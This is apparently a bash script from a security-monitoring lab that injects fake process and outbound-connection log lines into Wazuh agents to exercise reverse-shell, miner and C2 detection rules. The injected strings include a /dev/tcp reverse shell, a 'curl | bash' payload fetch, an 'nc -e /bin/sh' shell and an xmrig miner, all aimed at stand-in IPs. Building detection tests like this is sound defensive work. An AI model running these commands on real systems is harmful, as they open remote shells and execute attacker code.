#!/bin/bash
# ============================================
# Linux Process & Outbound ESTABLISHED Telemetry
# ============================================
# Mensimulasikan snapshot proses Linux (`ps`) dan koneksi outbound
# ESTABLISHED (`ss -tnp state established`) yang ditulis ke
# /var/log/soc-telemetry.log pada kedua agent.
#   - proses mencurigakan / reverse shell / miner -> 100070-100073
#   - outbound ESTABLISHED ke port C2 / IP publik -> 100080-100083
# Inventory nyata proses & port juga dikumpulkan syscollector setiap 5 menit
# ke index wazuh-states-inventory-processes / -ports.

SCRIPT_DIR="$(cd "$(dirname "$0")/.." && pwd)"
source "$SCRIPT_DIR/orchestrator.conf"
source "$SCRIPT_DIR/inject-common.sh"

ATTACKER_IP="203.0.113.77"
C2_IP="203.0.113.77"
COUNT=$(get_attack_lines)

log_orch "scenario=PROCESS-C2 attacker=${ATTACKER_IP} targets=${AGENTS_SHARED},${AGENTS_MULTI}"

for agent in "$AGENTS_SHARED" "$AGENTS_MULTI"; do
    LOCAL_IP="172.23.0.10"
    if [[ "$agent" == "$AGENTS_MULTI" ]]; then
        LOCAL_IP="172.23.0.11"
    fi

    # ---- Baseline proses & koneksi internal ----
    inject_soc_telemetry "$agent" \
        'PROC pid=101 ppid=1 user=root comm=apache2 args="/usr/sbin/apache2 -k start"'
    inject_soc_telemetry "$agent" \
        'PROC pid=102 ppid=1 user=mysql comm=mariadbd args="/usr/sbin/mariadbd"'
    inject_soc_telemetry "$agent" \
        "OUTBOUND user=www-data srcip=${LOCAL_IP} srcport=48322 dstip=172.23.0.2 dstport=9200 state=ESTABLISHED pid=101 comm=apache2"

    # ---- Proses mencurigakan (post-exploit / reverse shell / miner) ----
    inject_soc_telemetry "$agent" \
        'PROC pid=4210 ppid=4199 user=www-data comm=bash args="bash -i >& /dev/tcp/203.0.113.77/4444 0>&1"'
    inject_soc_telemetry "$agent" \
        'PROC pid=4211 ppid=4199 user=www-data comm=curl args="curl -s http://203.0.113.77/p.sh | bash"'
    inject_soc_telemetry "$agent" \
        'PROC pid=4212 ppid=4210 user=www-data comm=sh args="/bin/sh -c id; whoami; uname -a"'
    inject_soc_telemetry "$agent" \
        'PROC pid=4213 ppid=1 user=www-data comm=xmrig args="/tmp/.cache/xmrig -o 198.51.100.23:3333"'
    inject_soc_telemetry "$agent" \
        'PROC pid=4214 ppid=4210 user=www-data comm=nc args="nc -e /bin/sh 203.0.113.77 4444"'

    # ---- Outbound ESTABLISHED (C2, web user eksternal, admin/DB port) ----
    for ((i=0; i<COUNT/6; i++)); do
        inject_soc_telemetry "$agent" \
            "OUTBOUND user=www-data srcip=${LOCAL_IP} srcport=48322 dstip=${C2_IP} dstport=4444 state=ESTABLISHED pid=4210 comm=bash"
        inject_soc_telemetry "$agent" \
            "OUTBOUND user=www-data srcip=${LOCAL_IP} srcport=48322 dstip=198.51.100.23 dstport=9001 state=ESTABLISHED pid=4213 comm=xmrig"
    done
    for ((i=0; i<COUNT/10; i++)); do
        inject_soc_telemetry "$agent" \
            "OUTBOUND user=www-data srcip=${LOCAL_IP} srcport=48322 dstip=8.8.8.8 dstport=443 state=ESTABLISHED pid=4211 comm=curl"
        inject_soc_telemetry "$agent" \
            "OUTBOUND user=root srcip=${LOCAL_IP} srcport=48322 dstip=203.0.113.90 dstport=22 state=ESTABLISHED pid=4300 comm=ssh"
    done
done

log_orch "scenario=PROCESS-C2 phase=DONE attacker=${ATTACKER_IP}"
